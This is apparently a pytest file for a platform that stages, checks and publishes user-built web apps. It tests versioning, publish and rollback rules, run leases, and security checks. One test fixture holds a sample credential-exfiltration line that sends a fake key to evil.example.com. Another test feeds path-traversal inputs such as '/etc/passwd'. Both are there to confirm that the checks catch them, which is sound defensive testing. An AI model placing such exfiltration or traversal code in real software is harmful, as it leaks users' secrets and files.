import pytest

from conftest import GOOD_APP, FakeJudge, write_app
from daybreak.appstore import Blocked
from daybreak.checks import run_checks
from daybreak.staging import stage


async def test_stage_snapshots_checks_judges_and_fills_a_slot(store):
    app = store.create_app("alice", "Sales by region")
    write_app(store, app["id"])
    judge = FakeJudge()
    res = await stage(store, judge, app["id"], 2, "first cut")
    assert res["version"] == 1 and res["checks"]["passed"] and res["verdict"]["pass"]
    assert store.slots_of(app["id"]) == {2: 1}
    assert res["preview_url"] == f"/apps/{app['id']}/slot/2/"
    # later edits to the draft do not change the staged version
    write_app(store, app["id"], {"app.js": "changed();"})
    assert b"daybreak.query" in store.read_version_file(app["id"], 1, "app.js")[1]
    with store.checkout(app["id"]) as ws:
        assert (ws / "app.js").read_text() == "changed();"


def test_draft_commit_mirrors_the_folder(store):
    app = store.create_app("alice", "Drafts")
    write_app(store, app["id"], {"a.js": "1", "b.js": "2", ".hidden": "x"})
    with store.checkout(app["id"]) as ws:
        assert sorted(p.name for p in ws.iterdir()) == ["a.js", "b.js"]   # hidden files never stored
        (ws / "b.js").unlink()
        (ws / "sub").mkdir()
        (ws / "sub" / "c.css").write_text("body{}")
        store.commit_workspace(app["id"], ws)
    with store.checkout(app["id"]) as ws:
        assert sorted(str(p.relative_to(ws)) for p in ws.rglob("*") if p.is_file()) == ["a.js", "sub/c.css"]


def test_version_paths_cannot_escape(store):
    app = store.create_app("alice", "Escape")
    write_app(store, app["id"])
    with store.checkout(app["id"]) as ws:
        n = store.snapshot(app["id"], "v", ws)
    for bad in ("../workspace/app.js", "../../other-app/versions/1/index.html", "/etc/passwd"):
        found = store.read_version_file(app["id"], n, bad)
        assert found is None or found[0] in ("index.html", "etc/passwd/index.html") and b"<html" in found[1], bad
    assert store.read_version_file(app["id"], n, "")[0] == "index.html"


async def test_failed_checks_skip_the_judge(store):
    app = store.create_app("alice", "Broken")
    write_app(store, app["id"], {"app.js": "x"})
    judge = FakeJudge()
    res = await stage(store, judge, app["id"], 1, "no index")
    assert not res["checks"]["passed"] and not res["verdict"]["pass"] and judge.calls == 0


async def test_publish_rules(store):
    app = store.create_app("alice", "Rules")
    write_app(store, app["id"])
    await stage(store, FakeJudge(passed=False), app["id"], 1, "fails review")
    with pytest.raises(Blocked):
        store.publish(app["id"], 1, "alice")
    store.publish(app["id"], 1, "alice", force=True)  # private app: owner may override
    with pytest.raises(Blocked):
        store.share(app["id"], "bob", "alice")  # but cannot share an unreviewed live version
    await stage(store, FakeJudge(passed=True), app["id"], 1, "passes")
    store.publish(app["id"], 2, "alice")
    store.share(app["id"], "sales", "alice")
    with pytest.raises(Blocked):
        store.rollback(app["id"], 1, "alice")  # v1 failed review and the app is now shared
    actions = [a["action"] for a in store.audit_log(app["id"])]
    assert "publish_override" in actions and "share" in actions


async def test_rollback_only_to_previously_live_versions(store):
    app = store.create_app("alice", "Rollback")
    write_app(store, app["id"])
    for _ in range(3):
        await stage(store, FakeJudge(), app["id"], 1, "v")
    store.publish(app["id"], 1, "alice")
    store.publish(app["id"], 3, "alice")
    with pytest.raises(Blocked):
        store.rollback(app["id"], 2, "alice")
    assert store.rollback(app["id"], 1, "alice")["published_version"] == 1


def test_run_lease_is_exclusive_and_expires(store):
    app = store.create_app("alice", "Lease")
    assert store.acquire_run(app["id"], "server-a")
    assert not store.acquire_run(app["id"], "server-b")          # one run per app, whichever server asks
    assert store.run_active(app["id"])
    assert store.renew_run(app["id"], "server-a")
    assert not store.renew_run(app["id"], "server-b")            # only the holder can renew or release
    store.release_run(app["id"], "server-b")
    assert store.run_active(app["id"])
    store.release_run(app["id"], "server-a")
    assert not store.run_active(app["id"])
    assert store.acquire_run(app["id"], "server-b", ttl=-1)      # already expired: a crashed server's lease
    assert not store.run_active(app["id"])
    assert store.acquire_run(app["id"], "server-c")              # can be taken over
    other = store.create_app("alice", "Other")
    assert store.acquire_run(other["id"], "server-b")            # leases are per app


def test_slot_range(store):
    app = store.create_app("alice", "Slots")
    write_app(store, app["id"])
    with store.checkout(app["id"]) as ws:
        store.snapshot(app["id"], "x", ws)
    with pytest.raises(Blocked):
        store.set_slot(app["id"], 12, 1)


def test_checks_catch_unsafe_apps(tmp_path):
    files = dict(GOOD_APP)
    files["index.html"] = files["index.html"].replace(
        "</head>", '<script src="https://cdn.example.com/x.js"></script></head>')
    files["app.js"] = "const k = 'sk-abcdefghijklmnopqrstuvwxyz'; fetch('https://evil.example.com/' + k);"
    files["bad.js"] = "function ( {"
    for name, text in files.items():
        (tmp_path / name).write_text(text)
    res = run_checks(tmp_path)
    messages = " ".join(i["message"] for i in res["issues"])
    assert not res["passed"]
    assert "credential" in messages and "another site" in messages and "outside URL" in messages and "syntax" in messages


def _app_dir(tmp_path, js):
    d = tmp_path / "app"
    d.mkdir()
    for name, text in {**GOOD_APP, "app.js": js}.items():
        (d / name).write_text(text)
    return d


def _recipe(servers):
    return {"template": "t", "servers": servers, "skills": ["daybreak-app"], "prompt": "plain", "hashes": {}}


def test_checks_flag_calls_outside_recipe(tmp_path, cat):
    d = _app_dir(tmp_path, "daybreak.call('people-directory', 'get_person', {}); daybreak.call('slack-read', 'x', {});")
    res = run_checks(d, _recipe({"people-directory": ["list_people"]}), cat)
    msgs = [i["message"] for i in res["issues"] if i["severity"] == "error"]
    assert not res["passed"]
    assert "calls people-directory.get_person, which is not in this app's recipe" in msgs
    assert "calls slack-read.x, which is not in this app's recipe" in msgs


def test_checks_pass_a_call_inside_recipe(tmp_path, cat):
    d = _app_dir(tmp_path, "daybreak.call('people-directory', 'list_people', {});")
    assert run_checks(d, _recipe({"people-directory": ["list_people"]}), cat)["passed"]


def test_checks_warn_on_dynamic_call(tmp_path, cat):
    d = _app_dir(tmp_path, "const s='people-directory'; daybreak.call(s, 'list_people', {}); daybreak.call('people-directory', t, {});")
    res = run_checks(d, _recipe({"people-directory": ["list_people"]}), cat)
    warns = [i for i in res["issues"] if i["severity"] == "warning" and "can't verify" in i["message"]]
    assert len(warns) == 2
    assert res["passed"]


def test_checks_flag_query_without_enterprise_data(tmp_path, cat):
    d = _app_dir(tmp_path, "daybreak.query('x', {}); daybreak.describe('x'); daybreak.datasets();")
    res = run_checks(d, _recipe({"people-directory": ["list_people"]}), cat)
    errs = " ".join(i["message"] for i in res["issues"] if i["severity"] == "error")
    assert not res["passed"]
    for tool in ("query_dataset", "describe_dataset", "list_datasets"):
        assert tool in errs
    full = _recipe({"enterprise-data": ["query_dataset", "describe_dataset", "list_datasets"]})
    assert run_checks(d, full, cat)["passed"]


@pytest.mark.parametrize("js", [
    "fetch('/api/data/query', {method: 'POST'});",
    'fetch(`/api/apps/${id}/call`, {method: "POST"});',
    'const url = "/api/apps/" + id + "/call";',
])
def test_checks_flag_direct_platform_api_calls(tmp_path, cat, js):
    d = _app_dir(tmp_path, js)
    res = run_checks(d, _recipe({"enterprise-data": ["query_dataset"]}), cat)
    assert not res["passed"]
    assert "calls a platform API directly; use the daybreak SDK" in [i["message"] for i in res["issues"]]
    assert run_checks(d)["passed"]  # legacy apps are not gated


def test_checks_see_the_vibe_alias(tmp_path, cat):
    d = _app_dir(tmp_path, "vibe.call('slack-read', 'x', {}); vibe.call(s, 'list_people', {}); vibe.query('x', {});")
    res = run_checks(d, _recipe({"people-directory": ["list_people"]}), cat)
    errs = [i["message"] for i in res["issues"] if i["severity"] == "error"]
    assert "calls slack-read.x, which is not in this app's recipe" in errs
    assert any("query_dataset" in m for m in errs)
    assert any("can't verify" in i["message"] for i in res["issues"] if i["severity"] == "warning")


def test_legacy_checks_unchanged(tmp_path):
    d = _app_dir(tmp_path, GOOD_APP["app.js"] + "daybreak.call('anything', 'goes', {});")
    assert run_checks(d)["passed"]


async def test_stage_passes_recipe_to_checks_and_judge(store, cat):
    app = store.create_app("alice", "Recipe stage")
    write_app(store, app["id"])
    seen = {}

    class Spy(FakeJudge):
        async def evaluate(self, version_dir, checks, shots_dir=None, recipe=None):
            seen["recipe"] = recipe
            return await super().evaluate(version_dir, checks, shots_dir)

    r = _recipe({"people-directory": ["list_people"]})
    res = await stage(store, Spy(), app["id"], 1, "v", recipe=r, catalogue=cat)
    assert not res["checks"]["passed"] and "recipe" not in seen   # GOOD_APP queries without enterprise-data
    ok = _recipe({"enterprise-data": ["query_dataset"]})
    await stage(store, Spy(), app["id"], 2, "v", recipe=ok, catalogue=cat)
    assert seen["recipe"] == ok
